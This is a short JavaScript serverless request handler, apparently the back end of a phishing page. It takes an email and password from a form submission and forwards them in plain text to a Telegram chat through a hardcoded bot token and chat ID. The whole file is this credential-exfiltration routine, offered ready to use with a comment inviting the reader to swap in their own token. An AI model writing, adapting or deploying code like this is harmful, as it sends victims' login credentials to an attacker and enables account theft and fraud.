export default async function handler(req, res) {
  if (req.method === "POST") {
    const { email, password } = req.body;

    // You can Replace with your Telegram Bot Token and Chat ID
    const BOT_TOKEN = "8225695325:AAEEPh6BuzMySCl6-SFFZcGKxoovNkADP7g";
    const CHAT_ID = "7198785626";

    try {
      const telegramRes = await fetch(
        `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: CHAT_ID,
            text: `📩 Email: ${email}\n🔑 Password: ${password}`,
          }),
        }
      );

      if (!telegramRes.ok) {
        throw new Error("Failed to send message to Telegram");
      }

      return res.status(200).json({ message: "Message sent successfully" });
    } catch (error) {
      console.error("Telegram error:", error);
      return res.status(500).json({ message: "Failed to send message" });
    }
  } else {
    return res.status(405).json({ message: "Method Not Allowed" });
  }
}
